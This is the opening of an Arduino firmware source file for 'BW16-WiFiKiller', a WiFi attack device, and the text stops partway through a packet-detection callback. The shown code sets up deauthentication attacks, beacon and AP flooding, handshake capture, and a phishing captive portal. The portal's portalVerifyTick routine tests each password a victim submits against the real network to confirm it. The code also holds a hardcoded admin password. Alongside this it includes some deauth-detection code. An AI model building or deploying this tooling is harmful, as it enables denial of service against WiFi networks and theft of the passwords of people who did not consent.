/**
 * @file BW16-Tools.ino
 * @author FlyingIce
 * @brief BW16 WIFI Tools
 * @version 0.1
 * @date 2025-09-03
 * @link https://github.com/FlyingIceyyds/BW16-Tools
 */

//引入魔改sdk
#include "SDK/WiFi.h"
#include "SDK/WiFiServer.h"
#include "SDK/WiFiClient.h"
#include "SDK/WiFi.cpp"
#include "SDK/WiFiClient.cpp"
#include "SDK/WiFiServer.cpp"
#include "SDK/WiFiSSLClient.cpp"
#include "SDK/WiFiUdp.cpp"

#include "wifi_conf.h"
#include "SDK_Stubs.h"
#include "bw16_font_cn.h"
#include "wifi_cust_tx.h"
void LinkJammer();
#include "wifi_util.h"
#include "wifi_structures.h"

#undef max
#undef min
#undef rand
#include <vector>
#include <utility>
#include "debug.h"
#include <Wire.h>
#include <algorithm>

// 轻量SSID去重集合(替代 std::set, 避免把libstdc++红黑树/异常链路带入镜像)
struct SsidSet {
  String items[80];
  int count;
  SsidSet() : count(0) {}
  bool contains(const String& s) {
    for (int i = 0; i < count; i++) { if (items[i] == s) return true; }
    return false;
  }
  void insert(const String& s) { if (count < 80) { items[count++] = s; } }
  void clear() { count = 0; }
};


// ============================================================
//  BW16-WiFiKiller —— 全中文增强版固件
//  基于 FlyingIceyyds/BW16-Tools (GPL-3.0)
// ============================================================
// ===== 版本开关 =====
// ENABLE_BLE=0 稳定版（纯WiFi，内存充裕最稳定）
// ENABLE_BLE=1 全能版（含BLE蓝牙：扫描/信标广播/弹窗攻击，内存紧张）
#ifndef ENABLE_BLE
#define ENABLE_BLE 0
#endif

// ===== 固件版本标识(串口开机横幅会打印,烧录助手据此识别固件) =====
#define FW_NAME    "BW16-WiFiKiller"
#define FW_VERSION "v1.9.3"

#if ENABLE_BLE
  #define FW_BUILD "FULL"
#else
  #define FW_BUILD "STABLE"
#endif

// 引入web页面
#include "WebPages/web_admin.h"
#include "WebPages/web_auth1.h"
#include "WebPages/web_auth2.h"
#include "web_config.h"
// Handshake capture module
#include "handshake.h"
// A/B 双分区固件升级模块
#include "OTAAb.h"

// Fallback for FPSTR on cores that don't define it
#ifndef FPSTR
class __FlashStringHelper; // forward declaration for Arduino-style flash string helper
#define FPSTR(p) (reinterpret_cast<const __FlashStringHelper *>(p))
#endif

// 引入DNSServer
#include "DNSServer.h"

// Display
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include <U8g2_for_Adafruit_GFX.h>
U8G2_FOR_ADAFRUIT_GFX u8g2_for_adafruit_gfx;
#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET -1
Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);
// Face standby includes
#include "face/Common.h"
#include "face/Face.h"
#include "face/FaceEmotions.hpp"
// Force-include face sources so Arduino builder links them
#include "face/AsyncTimer.cpp"
#include "face/Eye.cpp"
#include "face/EyeBlink.cpp"
#include "face/EyeTransformation.cpp"
#include "face/EyeTransition.cpp"
#include "face/EyeVariation.cpp"
#include "face/BlinkAssistant.cpp"
#include "face/LookAssistant.cpp"
#include "face/FaceExpression.cpp"
#include "face/FaceBehavior.cpp"
#include "face/Face.cpp"

// Provide adapter instance for face module
U8g2Adapter u8g2;

// Standby face state
static bool g_standbyFaceActive = false;
static Face* g_face = nullptr;
static unsigned long g_faceLastRandomizeMs = 0;
static const unsigned long FACE_RANDOMIZE_INTERVAL_MS = 4000;

const int UI_RIGHT_GUTTER = 10; // 右侧预留滚动条与箭头区域（加宽以留出更协调的间距）
// 动画配置（优化启动速度）
const int ANIM_STEPS = 6;       // 动画步数（更顺滑）
const int ANIM_DELAY_MS = 0;    // 通用每步延时（非选择框移动场景）
// 统一选择框移动总时长（毫秒）：略慢于当前首页，略快于SSID页
const int SELECT_MOVE_TOTAL_MS = 60;
// 动画刷帧频率控制：每隔多少帧调用一次 display.display（减少刷新次数）
const int DISPLAY_FLUSH_EVERY_FRAMES = 2;
// 启动动画（更短）
const int TITLE_FRAMES = 20;     // 增加闪烁次数（启动仍保持<1s）
const int TITLE_DELAY_MS = 25;   // 每帧延时
// 控制选择动画是否跳过（用于翻页时避免重复播放）
static bool g_skipNextSelectAnim = false;

// 按键引脚定义
#define BTN_DOWN PA12
#define BTN_UP PA27
#define BTN_OK PA13
#define BTN_BACK PB2

// ============================================================
// [v1.5~v1.9] 设置扇区变量 + 按键映射宏 + 自动热点 + 批量攻击状态
// 设置扇区 0x1FC000 布局: 魔数BW16S2@0, swap@8, ssid@16[33], pass@56[65],
// admin@128[33], autostart@170, pins@171..174(0xFF=未设置), 共192字节
// ============================================================
char g_apSsid[33]    = WEB_UI_SSID_DEFAULT;
char g_apPass[65]    = WEB_UI_PASSWORD_DEFAULT;
char g_adminPass[33] = "Forinxy0";
bool g_keySwap       = false;
bool g_apAutostart   = true;
unsigned long g_rebootAt = 0;
uint8_t g_keyPins[4] = { BTN_UP, BTN_DOWN, BTN_OK, BTN_BACK };  // 上/下/确认/返回(数字引脚号)
unsigned long g_webScanStartMs = 0;     // [v1.7] 扫描开始时间(看门狗 25s)

#undef WEB_UI_SSID
#define WEB_UI_SSID g_apSsid
#undef WEB_UI_PASSWORD
#define WEB_UI_PASSWORD g_apPass
#define KEY_UP_PIN()   (uint8_t)(g_keySwap ? g_keyPins[1] : g_keyPins[0])
#define KEY_DOWN_PIN() (uint8_t)(g_keySwap ? g_keyPins[0] : g_keyPins[1])
#define KEY_OK_PIN()   (uint8_t)(g_keyPins[2])
#define KEY_BACK_PIN() (uint8_t)(g_keyPins[3])

// LED引脚定义（BW16开发板）
#ifndef LED_R
#define LED_R AMB_D12  // Red LED
#endif
#ifndef LED_G
#define LED_G AMB_D10  // Green LED
#endif
#ifndef LED_B
#define LED_B AMB_D11  // Blue LED
#endif

// ===== Web Test Forward Declarations =====
bool startWebTest();
void stopWebTest();
void handleWebTest();
void drawWebTestMain();
void drawWebTestInfo();
void drawWebTestPasswords();
void drawWebTestStatus();
void handleWebTestClient(WiFiClient& client);
void startBgWeb();            // [v1.9.3] 开机后台启动热点+Web, 屏幕进主菜单
void webuiBackgroundTick();   // [v1.9.3] 菜单模式下并行服务网页后台
void sendWebTestPage(WiFiClient& client);

// ===== UI Modal Forward Declaration =====
void showModalMessage(const String& line1, const String& line2 = String(""));
bool showConfirmModal(const String& line1,
                      const String& leftHint = String("《 取消"),
                      const String& rightHint = String("确认 》"));
bool showSelectSSIDConfirmModal();

// ===== Home Menu: unified registry and actions =====
typedef void (*HomeAction)();
struct HomeMenuItem {
  const char* label;
  HomeAction action;
};

// Forward declarations for home actions (handlers)
void homeActionSelectSSID();
void homeActionAttackMenu();
void homeActionQuickScan();
void homeActionPhishing();
void homeActionConnInterfere();
void homeActionBeaconTamper();
void homeActionApFlood();
void homeActionAttackDetect();
void homeActionPacketMonitor();
void homeActionDeepScan();
void homeActionWebUI();
void homeActionQuickCapture();
void homeActionStations();
void drawStationsPage();
void homeActionOTA();
void checkLongPressStop();   // 长按“返回”键一键停止
void stopEverythingEmergency();
#if ENABLE_BLE
void homeActionBleMenu();    // BLE蓝牙功能入口（仅全能版）
void startWebBleBeacon(int category);
void startWebBlePopup(int popupId);
void stopWebBle();
void executeWebBle();
#endif

// VARIABLES
typedef struct {
  String ssid;
  String bssid_str;
  uint8_t bssid[6];

  short rssi;
  uint channel;
  int security_type;
} WiFiScanResult;

// ===== Handshake WebUI State =====
extern bool hs_sniffer_running;
static WiFiScanResult hs_selected_network = {};
static bool hs_has_selection = false;

// SelectedAP defined in handshake.h
SelectedAP _selectedNetwork;

// Provide AP_Channel compatible getter used by handshake.h
String AP_Channel = String(0);

// static String bytesToStr(const uint8_t* mac, int len) { // 未使用的函数
//   char buf[3*6];
//   int n = 0; for (int i=0;i<len;i++){ n += snprintf(buf+n, sizeof(buf)-n, i==len-1?"%02X":"%02X:", mac[i]); }
//   return String(buf);
// }

// Credentials for you Wifi network
char *ssid = "";
char *pass = "";
int allChannels[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165};
// 信标攻击频段选择：0=综合, 1=5G, 2=2.4G
int beaconBandMode = 0;

// ===== URL/HTTP helpers =====
// 解码 application/x-www-form-urlencoded 的百分号编码（UTF-8字节级解码）
/**
 * @brief Decode percent-encoded application/x-www-form-urlencoded text.
 *
 * Replaces '+' with space and decodes %HH sequences as raw UTF-8 bytes.
 * Invalid sequences are preserved as-is.
 *
 * @param input Input string to decode.
 * @return Decoded string.
 */
static String urlDecode(const String& input) {
  String out;
  out.reserve(input.length());
  for (size_t i = 0; i < (size_t)input.length(); i++) {
    char c = input[(int)i];
    if (c == '+') {
      out += ' ';
    } else if (c == '%' && i + 2 < (size_t)input.length()) {
      char h1 = input[(int)i + 1];
      char h2 = input[(int)i + 2];
      auto hexVal = [](char ch) -> int {
        if (ch >= '0' && ch <= '9') return ch - '0';
        if (ch >= 'A' && ch <= 'F') return ch - 'A' + 10;
        if (ch >= 'a' && ch <= 'f') return ch - 'a' + 10;
        return -1;
      };
      int v1 = hexVal(h1);
      int v2 = hexVal(h2);
      if (v1 >= 0 && v2 >= 0) {
        char decoded = (char)((v1 << 4) | v2);
        out += decoded;
        i += 2;
      } else {
        // 非法编码，按原样保留
        out += c;
      }
    } else {
      out += c;
    }
  }
  return out;
}

// 将UTF-8字符串按字节安全截断到不超过maxBytes（不截断在多字节中间）
/**
 * @brief Truncate a UTF-8 string by byte length without splitting multibyte chars.
 *
 * @param input Source UTF-8 string.
 * @param maxBytes Maximum number of bytes allowed in the result.
 * @return Truncated string not exceeding maxBytes.
 */
static String utf8TruncateByBytes(const String& input, int maxBytes) {
  if (maxBytes <= 0) return String("");
  const char* s = input.c_str();
  int len = (int)strlen(s);
  if (len <= maxBytes) return input;
  int bytes = 0;
  int lastSafe = 0;
  for (int i = 0; i < len; ) {
    unsigned char c = (unsigned char)s[i];
    int charLen = 1;
    if ((c & 0x80) == 0x00) {
      charLen = 1; // 0xxxxxxx
    } else if ((c & 0xE0) == 0xC0) {
      charLen = 2; // 110xxxxx
    } else if ((c & 0xF0) == 0xE0) {
      charLen = 3; // 1110xxxx
    } else if ((c & 0xF8) == 0xF0) {
      charLen = 4; // 11110xxx
    } else {
      // 非法前缀，按单字节处理，避免死循环
      charLen = 1;
    }
    if (bytes + charLen > maxBytes) break;
    bytes += charLen;
    lastSafe = i + charLen;
    i += charLen;
  }
  String out;
  out.reserve(bytes);
  for (int i = 0; i < lastSafe; i++) out += s[i];
  return out;
}

static inline bool is24GChannel(int ch) {
  return ch >= 1 && ch <= 14;
}

 

static inline bool is5GChannel(int ch) {
  return ch >= 36; // 简化判断：常见5G信道在36及以上
}

bool BeaconBandMenu();
void StableBeacon();
int current_channel = 1;
std::vector<WiFiScanResult> scan_results;
std::vector<int> SelectedVector;
// 选择状态标记：与 scan_results 一一对应，0 未选中 / 1 选中（用于 O(1) 查询）
std::vector<uint8_t> selectedFlags;
// 未使用，移除多余的运行状态标志
// bool deauth_running = false;
// deauth_bssid 不再需要临时缓冲，直接传指针更高效
uint8_t becaon_bssid[6];
// 移除未使用的SSID展示变量
// String SelectedSSID;
// String SSIDCh;
// 全局未使用（各处使用局部常量），移除
// unsigned long SCROLL_DELAY = 300; // 滚动延迟时间
int attackstate = 0;
int menustate = 0;
int deauthstate = 0; 
int scrollindex = 0;
int perdeauth = 10;  // 增加攻击强度

// ===== 攻击强度档位（“攻击强度设置”菜单可调） =====
// 0=标准(温和省电) 1=增强(默认，原版强度) 2=极限(激进全速，务必供电稳定)
int g_attackPowerLevel = 1;
static const int g_powerPerdeauth[]   = {5, 10, 25};   // 解除认证攻击：每轮批量帧数
static const int g_powerBeaconBurst[] = {3, 5, 10};    // 信标洪水：每轮发送帧数
int attackPowerPerdeauth()   { return g_powerPerdeauth[g_attackPowerLevel]; }
int attackPowerBeaconBurst() { return g_powerBeaconBurst[g_attackPowerLevel]; }
void homeActionAttackSettings();
void homeActionKeyTest();
void homeActionKeySwap();
bool loadSettings();
void saveSettings();
void reinitKeys();
void restoreApChannel();
void webBatchDeauthClear();
uint8_t pinNameToNum(const String& name);
void scankeyToggle();
void scankeyTick();
int num = 0; // 添加全局变量声明

// 首页分页起始索引（与攻击页相同的滚动效果）
int homeStartIndex = 0;
// 首页相对选择索引（与攻击页的attackstate类似）
int homeState = 0; // 初始化为0，对应第一项

// Unified registry: add new items here only (main menu)
static const HomeMenuItem g_homeMenuItems[] = {
  {"选择AP/SSID",            homeActionSelectSSID},
  {"常规攻击[Attack]",       homeActionAttackMenu},
  {"快速扫描[Scan]",         homeActionQuickScan},
  {"密码钓鱼[Phishing]",     homeActionPhishing},
  {"连接/信道干扰[CI]",      homeActionConnInterfere},
  {"广播黑洞[BBH]",           homeActionBeaconTamper},
  {"AP洪水攻击[Dos]",        homeActionApFlood},
  {"攻击强度设置",            homeActionAttackSettings},
#if ENABLE_BLE
  {"蓝牙BLE功能",             homeActionBleMenu},
#endif
  {"攻击帧检测[Detect]",     homeActionAttackDetect},
  {"监视器[Monitor]",        homeActionPacketMonitor},
  {"深度扫描 DeepScan",      homeActionDeepScan},
  {"快速抓包[Capture]",      homeActionQuickCapture},
  {"在线客户端[Stations]",   homeActionStations},
  {"按键测试[Keys]",         homeActionKeyTest},
  {"上下交换[Swap]",         homeActionKeySwap},
  {"固件升级[OTA]",          homeActionOTA},
  {"启动[Web UI]",           homeActionWebUI}
};
static const int g_homeMenuCount = (int)(sizeof(g_homeMenuItems) / sizeof(g_homeMenuItems[0]));
static inline int getHomeMaxItems() { return g_homeMenuCount; }
#define HOME_MAX_ITEMS (getHomeMaxItems())

const int HOME_PAGE_SIZE = 3;
const int HOME_ITEM_HEIGHT = 20; // 增加行高以占满屏幕高度
const int HOME_Y_OFFSET = 2;
const int HOME_RECT_HEIGHT = 18; // 增加矩形高度

// Web UI相关变量
bool web_ui_active = false;
bool g_bgWebActive = false;   // [v1.9.3] 后台Web模式: 热点+网页服务在后台跑, 屏幕留在主菜单
bool web_test_active = false;
bool web_server_active = false;
// ===== Web后台扩展状态 =====
bool g_webScanPending = false;          // 网页发起的扫描：完成后需重启AP
bool g_webScanWentSta = false;          // 扫描期间是否真的切到了STA模式（决定是否需要恢复AP）
bool g_webDeauthActive = false;         // 网页发起的解除认证攻击
uint8_t g_webDeauthBssid[6] = {0};      // 网页攻击目标
int g_webDeauthChannel = 1;             // 网页攻击目标信道
unsigned long g_webDeauthCount = 0;     // 已发送帧计数
String g_webDeauthTargetName = "";      // 目标名（仅界面展示）
// 自定义信标参数（Web UI）——提前声明以便各路由引用
String g_customBeaconSSID;
bool g_customBeaconStable = false;      // 复用稳定/暴力参数设计
bool dns_server_active = false;
// Handshake sniffer running flag (used by WebUI and handshake.h)
bool hs_sniffer_running = false;

// 快速抓包相关变量
bool quick_capture_active = false;
bool quick_capture_completed = false;
int quick_capture_mode = 0; // 0=主动, 1=被动, 2=高效
unsigned long quick_capture_start_time = 0;

// ============ 非阻塞攻击状态管理系统 ============
// 攻击运行状态枚举
enum AttackMode {
  ATTACK_IDLE = 0,
  ATTACK_SINGLE,
  ATTACK_MULTI,
  ATTACK_AUTO_SINGLE,
  ATTACK_AUTO_MULTI,
  ATTACK_ALL,
  ATTACK_BEACON_DEAUTH
};

// 非阻塞攻击状态管理
struct DeauthAttackState {
  AttackMode mode;
  bool running;
  
  // 时间管理
  unsigned long lastPacketMs;
  unsigned long lastUIUpdateMs;
  unsigned long lastButtonCheckMs;
  unsigned long lastLEDToggleMs;
  unsigned long lastScanMs;
  
  // 目标索引管理
  size_t currentTargetIndex;
  size_t currentChannelBucketIndex;
  size_t currentBssidIndexInBucket;
  
  // 统计
  int packetCount;
  bool ledState;
  
  // 配置
  unsigned int packetsPerCycle;
  unsigned int uiUpdateInterval;
  unsigned int buttonCheckInterval;
  unsigned int ledBlinkInterval;
  
  // 信道缓存
  int lastChannel;
  bool channelSet;
};

// 全局攻击状态实例
DeauthAttackState g_deauthState = {
  .mode = ATTACK_IDLE,
  .running = false,
  .lastPacketMs = 0,
  .lastUIUpdateMs = 0,
  .lastButtonCheckMs = 0,
  .lastLEDToggleMs = 0,
  .lastScanMs = 0,
  .currentTargetIndex = 0,
  .currentChannelBucketIndex = 0,
  .currentBssidIndexInBucket = 0,
  .packetCount = 0,
  .ledState = false,
  .packetsPerCycle = 10,
  .uiUpdateInterval = 500,
  .buttonCheckInterval = 100,
  .ledBlinkInterval = 500,
  .lastChannel = -1,
  .channelSet = false
};
unsigned long quick_capture_end_time = 0;

// 钓鱼模式一次性锁：关闭后禁止再次启动，需重启设备
bool g_webTestLocked = false;
// WebUI一次性锁：启动过后禁止启动AP模式，需重启设备
bool g_webUILocked = false;
//作用：防止部分资源无法释放导致DNSServer启动异常，强制门户不生效

DNSServer dnsServer;
WiFiServer web_server(WEB_SERVER_PORT);
WiFiClient web_client;
unsigned long last_web_check = 0;
const unsigned long WEB_CHECK_INTERVAL = 100; // Web客户端检查间隔

// Web Test 动态配置（根据所选SSID设置）
String web_test_ssid_dynamic = WEB_TEST_SSID;
int web_test_channel_dynamic = WEB_TEST_CHANNEL;
// Web Test 提交文本日志
std::vector<String> web_test_submitted_texts;
static int webtest_password_scroll = 0;
static int webtest_password_cursor = 0;
// Web Test OLED 页面状态：0=主页面，1=接入点信息，2=密码列表，3=运行状态
static int webtest_ui_page = 0;
// 最近一次接收到密码的时间戳，用于主页高亮显示一秒
static bool webtest_border_always_on = false;
static int webtest_flash_remaining_toggles = 0; // 4 toggles = 闪烁两下
static unsigned long webtest_last_flash_toggle_ms = 0;
static bool webtest_border_flash_visible = true;
	// 钓鱼模式：目标BSSID与定期Deauth控制
	static bool phishingHasTarget = false;
	static uint8_t phishingTargetBSSID[6] = {0};
	static unsigned long lastPhishingDeauthMs = 0;
	static unsigned long lastPhishingBroadcastMs = 0;
	static int phishingDeauthInterval = 500; // 动态间隔：根据客户端连接情况调整
	static int phishingBatchSize = 10; // 动态批次数：根据客户端连接情况调整

// ============ 钓鱼密码自动验证(v1.3) ============
// 受害者在钓鱼门户提交密码后, 设备用STA接口拿它尝试连接真实AP: 连上=正确
static std::vector<uint8_t> web_test_verify_status;  // 与提交记录一一对应: 0=未验证 1=正确 2=错误 3=验证中
static bool g_portalVerifyBusy = false;
static int g_portalVerifyIdx = -1;
static String g_portalVerifyPass = "";
static String g_portalVerifySsid = "";

static void portalVerifyTick() {
  if (!g_portalVerifyBusy || g_portalVerifyIdx < 0) return;
  while ((int)web_test_verify_status.size() <= g_portalVerifyIdx) web_test_verify_status.push_back(0);
  web_test_verify_status[g_portalVerifyIdx] = 3;
  bool ok = false;
  String ssid = g_portalVerifySsid;
  if (ssid.length() > 0 && ssid.length() <= 32 && g_portalVerifyPass.length() > 0 && g_portalVerifyPass.length() <= 64) {
    Serial.print("[PhishingVerify] 正在验证提交的密码... ");
    char ssidBuf[33];                    // Ameba WiFi.begin 需要 char* 可写SSID
    strncpy(ssidBuf, ssid.c_str(), 32); ssidBuf[32] = 0;
    WiFi.begin(ssidBuf, g_portalVerifyPass.c_str());
    unsigned long t0 = millis();
    while (WiFi.status() != WL_CONNECTED && millis() - t0 < 8000) { delay(100); }
    ok = (WiFi.status() == WL_CONNECTED);
    WiFi.disconnect();
    int ch = AP_Channel.toInt();          // STA尝试可能切换信道, 恢复热点信道
    if (ch >= 1 && ch <= 196) wext_set_channel(WLAN0_NAME, ch);
    Serial.println(ok ? "正确[OK]" : "错误[NG]");
  }
  web_test_verify_status[g_portalVerifyIdx] = ok ? 1 : 2;
  g_portalVerifyBusy = false;
  g_portalVerifyIdx = -1;
}

// 攻击检测边框效果变量
static bool detect_border_always_on = false;
static int detect_flash_remaining_toggles = 0; // 4 toggles = 闪烁两下
static unsigned long detect_last_flash_toggle_ms = 0;
static bool detect_border_flash_visible = true;

// ============ 攻击检测（解除认证/断开关联帧侦测） ============
#if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
extern "C" {
#include "wifi_conf.h"
#include "SDK_Stubs.h"
#include "bw16_font_cn.h"
}
#endif
static volatile unsigned long g_detectDeauthCount = 0;
static volatile unsigned long g_detectDisassocCount = 0;
static bool g_attackDetectRunning = false;
static unsigned long g_attackDetectLastDrawMs = 0;
static unsigned long g_attackDetectLastChSwitchMs = 0;
static int g_attackDetectChIndex = 0; // 遍历当前信道组
static uint8_t g_localMacForDetect[6] = {0};
static volatile uint8_t g_lastDetectSrc[6] = {0};
static volatile uint8_t g_lastDetectKind = 0; // 0xC0 deauth, 0xA0 disassoc
static unsigned long g_lastDetectLogMs = 0;
static volatile uint16_t g_lastReason = 0;

// 数据包侦测相关变量
static bool g_packetDetectRunning = false;
static unsigned long g_packetDetectLastDrawMs = 0;
static volatile unsigned long g_packetCount = 0; // 数据包计数
static unsigned long g_packetCountLastReset = 0; // 上次重置计数的时间
static int g_packetDetectChannel = 1; // 当前监听的信道
static unsigned long g_packetDetectStartTime = 0; // 开始侦测的时间
static unsigned long g_packetDetectLastChannelSwitch = 0; // 上次切换信道的时间
static volatile unsigned long g_packetDetectTotalPackets = 0; // 总数据包数

// ============ 在线客户端探测(v1.3) ============
static bool g_stationScanRunning = false;       // 探测进行中(OLED页或Web发起)
static unsigned long g_stationScanStartMs = 0;  // 本轮探测开始时间
static int g_stationScanChannel = 1;            // 目标信道
static bool g_webStationScan = false;           // Web发起的探测(30秒自动结束)
static unsigned long g_webStationEndMs = 0;
static unsigned long g_packetDetectHistory[64] = {0}; // 历史数据包数量（用于图表）
static int g_packetDetectHistoryIndex = 0; // 历史数据索引

// 数据包侦测页面UI状态变量
static bool g_showDownIndicator = false; // 显示下键指示器
static bool g_showUpIndicator = false;   // 显示上键指示器

// 管理帧检测指示器
static bool g_showMgmtFrameIndicator = false; // 显示管理帧指示器
static unsigned long g_mgmtFrameIndicatorStartTime = 0; // 管理帧指示器开始时间
static const unsigned long MGMT_FRAME_INDICATOR_TIME = 1000; // 管理帧指示器显示时间（毫秒）

// 2.4G和5G信道列表
static const int channels24G[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14};
static const int channels5G[] = {36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165};
static const int channels24GCount = sizeof(channels24G) / sizeof(channels24G[0]);
static const int channels5GCount = sizeof(channels5G) / sizeof(channels5G[0]);

// 当前使用的信道列表索引
static int g_currentChannelListIndex = 0;
static bool g_using24G = true; // true=2.4G, false=5G

// 按键状态检测变量
static bool g_upKeyPressed = false;
static bool g_downKeyPressed = false;
static unsigned long g_upKeyPressTime = 0;
static unsigned long g_downKeyPressTime = 0;
static const unsigned long KEY_DEBOUNCE_MS = 50; // 按键防抖时间

// 信道预览相关变量
static bool g_channelPreviewMode = false;
static int g_previewChannel = 1;
static bool g_usingPreview24G = true;
static int g_previewChannelListIndex = 0;
static unsigned long g_lastPreviewSwitchTime = 0; // 上次预览切换的时间
static bool g_previewSwitchPending = false; // 防止重复切换的标志

// 信道组定义
enum ChannelGroupType {
  CHANNEL_GROUP_24G_5G_COMMON = 0,  // 2.4G+5G常用信道（默认）
  CHANNEL_GROUP_24G_ALL = 1,        // 2.4G全部信道
  CHANNEL_GROUP_5G_ALL = 2,         // 5G全部信道
  CHANNEL_GROUP_24G_5G_ALL = 3,     // 2.4G+5G全部信道
  CHANNEL_GROUP_COUNT
};

static int g_currentChannelGroup = CHANNEL_GROUP_24G_5G_COMMON; // 当前信道组

// 2.4G全部信道
static const uint8_t detectChannels24GAll[] = {1,2,3,4,5,6,7,8,9,10,11,12,13,14};

// 5G全部信道
static const uint8_t detectChannels5GAll[] = {36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165};

// 2.4G+5G常用信道（默认）
static const uint8_t detectChannels24G5GCommon[] = {1,6,11,3,8,13,36,40,44,48,149,153,157,161,165};

// 2.4G+5G全部信道
static const uint8_t detectChannels24G5GAll[] = {1,2,3,4,5,6,7,8,9,10,11,12,13,14,36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165};

// 获取当前信道组的信道数组和数量
static const uint8_t* getCurrentChannelGroup(int& count) {
  switch (g_currentChannelGroup) {
    case CHANNEL_GROUP_24G_ALL:
      count = sizeof(detectChannels24GAll) / sizeof(detectChannels24GAll[0]);
      return detectChannels24GAll;
    case CHANNEL_GROUP_5G_ALL:
      count = sizeof(detectChannels5GAll) / sizeof(detectChannels5GAll[0]);
      return detectChannels5GAll;
    case CHANNEL_GROUP_24G_5G_COMMON:
      count = sizeof(detectChannels24G5GCommon) / sizeof(detectChannels24G5GCommon[0]);
      return detectChannels24G5GCommon;
    case CHANNEL_GROUP_24G_5G_ALL:
      count = sizeof(detectChannels24G5GAll) / sizeof(detectChannels24G5GAll[0]);
      return detectChannels24G5GAll;
    default:
      count = sizeof(detectChannels24G5GCommon) / sizeof(detectChannels24G5GCommon[0]);
      return detectChannels24G5GCommon;
  }
}

// 获取当前信道组名称
static String getCurrentChannelGroupName() {
  switch (g_currentChannelGroup) {
    case CHANNEL_GROUP_24G_ALL:
      return "2.4G全部信道";
    case CHANNEL_GROUP_5G_ALL:
      return "5G全部信道";
    case CHANNEL_GROUP_24G_5G_COMMON:
      return "2.4G+5G常用信道";
    case CHANNEL_GROUP_24G_5G_ALL:
      return "2.4G+5G全部信道";
    default:
      return "2.4G+5G常用信道";
  }
}

// 获取当前信道组简称
static String getCurrentChannelGroupShortName() {
  switch (g_currentChannelGroup) {
    case CHANNEL_GROUP_24G_ALL:
      return "2.4G";
    case CHANNEL_GROUP_5G_ALL:
      return "5G";
    case CHANNEL_GROUP_24G_5G_COMMON:
      return "常用";
    case CHANNEL_GROUP_24G_5G_ALL:
      return "全部";
    default:
      return "常用";
  }
}

// 切换到下一个信道组
static void switchToNextChannelGroup() {
  g_currentChannelGroup = (g_currentChannelGroup + 1) % CHANNEL_GROUP_COUNT;
  g_attackDetectChIndex = 0; // 重置信道索引
  
  // 获取新信道组的第一个信道
  int count;
  const uint8_t* channels = getCurrentChannelGroup(count);
  if (count > 0) {
    wext_set_channel(WLAN0_NAME, channels[0]);
    Serial.print("[Detect] Switched to channel group: "); 
    Serial.print(getCurrentChannelGroupName());
    Serial.print(" (first channel: "); Serial.print(channels[0]); Serial.println(")");
  }
}



// BW16/RTL8720DN: 2.4GHz 常用检测信道（保留兼容性）
static const uint8_t detectChannels24G[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
static volatile unsigned long g_promiscCbHits = 0;
static volatile unsigned long g_mgmtFramesSeen = 0;
static volatile uint32_t g_subtypeHistogram[16] = {0};
static unsigned long g_detectStickyUntilMs = 0; // 发现攻击帧后粘滞停留在当前信道
// 事件缓冲区：回调→主循环
struct DetectEvent { uint8_t mac[6]; uint8_t kind; unsigned long ts; };
static volatile unsigned int g_evHead = 0, g_evTail = 0;
static DetectEvent g_evBuf[64];
// 可疑记录
struct SuspectRecord {
  uint8_t bssid[6];
  unsigned long deauthCount;
  unsigned long disassocCount;
  unsigned long lastSeenMs;
};
static std::vector<SuspectRecord> g_suspects;
static unsigned long g_totalDeauth = 0;
static unsigned long g_totalDisassoc = 0;
// UI 状态
static int g_detectUiMode = 0; // 0=主页,1=记录列表,2=统计页
static int g_recordsPage = 0;
// 驻留窗口内临时计数（用于触发"可疑记录"）
struct TempCount { uint8_t bssid[6]; unsigned int d; unsigned int a; };
static std::vector<TempCount> g_tempCounts;

#if defined(ARDUINO_AMEBAD) || defined(BOARD_RTL872X) || defined(AMEBAD)
extern "C" {
  int wifi_set_mgnt_rxfilter(uint8_t enable);
  typedef struct { uint8_t filter_mode; } promisc_filter_t;
  #ifndef PROMISC_FILTER_MASK_MGMT
  #define PROMISC_FILTER_MASK_MGMT 0x01
  #endif
  int wifi_set_promisc_filter(promisc_filter_t *f);
  int wifi_set_promisc_filter_reason(uint8_t enable);
}
#endif

// 混杂模式：AmebaD 使用 wifi_set_promisc(RTW_PROMISC_ENABLE/DISABLE,...)

// 解析简单802.11管理帧，统计Deauth/Disassoc
static void promiscDetectCallback(unsigned char *buf, unsigned int len, void *userdata) {
  (void)userdata;
  if (!buf || len < 24) {
    // 增加调试信息：记录短帧
    static unsigned long lastShortFrameLog = 0;
    if (millis() - lastShortFrameLog > 5000) {
      Serial.print("[Detect] Short frame received: len="); Serial.println(len);
      lastShortFrameLog = millis();
    }
    return;
  }
  
  g_promiscCbHits++;
  
  // 增加调试信息：记录所有接收到的帧
  static unsigned long lastFrameLog = 0;
  if (millis() - lastFrameLog > 10000) {
    Serial.print("[Detect] Frame received: len="); Serial.print(len);
    Serial.print(" buf[0]="); Serial.print(buf[0], HEX);
    Serial.print(" buf[1]="); Serial.println(buf[1], HEX);
    lastFrameLog = millis();
  }
  
  // 兼容多种SDK头偏移：0,4,8,24,32,36,40（实测不同固件可能前置头大小不同）
  const int tryOffsets[] = {0, 4, 8, 24, 32, 36, 40};
  for (size_t t = 0; t < sizeof(tryOffsets)/sizeof(tryOffsets[0]); t++) {
    int off = tryOffsets[t];
    if (len < (unsigned)(off + 24)) continue;
    const uint8_t *base = buf + off;
    uint16_t fc = (uint16_t)base[0] | ((uint16_t)base[1] << 8);
    uint8_t type = (fc >> 2) & 0x3;
    uint8_t subtype = (fc >> 4) & 0xF;
    
    // 记录所有管理帧类型
    if (type == 0) {
      g_mgmtFramesSeen++;
      if (subtype < 16) g_subtypeHistogram[subtype]++;
      
      // 增加调试信息：记录管理帧
